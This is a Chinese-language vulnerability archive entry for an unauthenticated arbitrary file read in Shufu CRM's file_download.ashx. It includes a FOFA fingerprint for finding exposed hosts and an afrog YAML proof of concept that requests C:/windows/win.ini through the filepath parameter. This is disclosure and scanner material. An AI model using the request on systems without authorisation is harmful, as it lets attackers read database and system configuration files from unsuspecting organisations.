---
title: 'shufu-crm-file-download-fileread: 数夫CRM客户关系管理系统 file_download.ashx 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 数夫CRM客户关系管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/shufu-crm-file-download-fileread.yaml
biupoc_url: https://poc.biu.life/ti/D_8-UTfU2PtkXeTjkVqmo4WLmqYr9xOVahKT6pA6U5wjlm4ok_WlyLGltU-UgS8OXVfQbRcL44R1U-nzhJDnxaqwzA8FXxMhD4f2f8QhQN3RI2bKhz9NeHQmq9S7eBfxGXcl3xPbjnRIitGWhpetFVvS8W8FdyiIFAV2AN2g
references:
- https://cn-sec.com/archives/4364656.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%95%B0%E5%A4%ABCRM/%E6%95%B0%E5%A4%ABCRM%E6%8E%A5%E5%8F%A3file_download%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- http://nucleinook.com/
---

# shufu-crm-file-download-fileread: 数夫CRM客户关系管理系统 file_download.ashx 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/D_8-UTfU2PtkXeTjkVqmo4WLmqYr9xOVahKT6pA6U5wjlm4ok_WlyLGltU-UgS8OXVfQbRcL44R1U-nzhJDnxaqwzA8FXxMhD4f2f8QhQN3RI2bKhz9NeHQmq9S7eBfxGXcl3xPbjnRIitGWhpetFVvS8W8FdyiIFAV2AN2g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：数夫CRM客户关系管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

数夫CRM客户关系管理系统 file_download.ashx 接口存在任意文件读取漏洞，未经身份验证攻击者可通过该漏洞读取系统重要文件（如数据库配置文件、系统配置文件）、数据库配置文件等等，导致网站处于极度不安全状态。fofa：icon_hash="-244202779"

## PoC

```yaml
id: shufu-crm-file-download-fileread

info:
  name: 数夫CRM客户关系管理系统 file_download.ashx 任意文件读取漏洞
  author: avic123
  severity: high
  verified: true
  description: |
    数夫CRM客户关系管理系统  file_download.ashx 接口存在任意文件读取漏洞，未经身份验证攻击者可通过该漏洞读取系统重要文件（如数据库配置文件、系统配置文件）、数据库配置文件等等，导致网站处于极度不安全状态。
    fofa：icon_hash="-244202779"
  reference:
    - https://cn-sec.com/archives/4364656.html
  tags: CRM,readfile
  created: 2025/08/13

rules:
  r0:
    request:
      method: GET
      path: /Web/common/Handler/file_download.ashx?filepath=C:/windows/win.ini
    expression: |
      response.status == 200 && 
      response.body.ibcontains(b"[fonts]") &&
      response.body.ibcontains(b"[extensions]")
expression: r0()
```

独立文件：[`pocs/2025/2025_shufu-crm-file-download-fileread-数夫crm客户关系管理系统-file-download-ashx-任意文件读取漏洞.yaml`](../../pocs/2025/2025_shufu-crm-file-download-fileread-数夫crm客户关系管理系统-file-download-ashx-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/shufu-crm-file-download-fileread.yaml
- https://cn-sec.com/archives/4364656.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%95%B0%E5%A4%ABCRM/%E6%95%B0%E5%A4%ABCRM%E6%8E%A5%E5%8F%A3file_download%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- http://nucleinook.com/
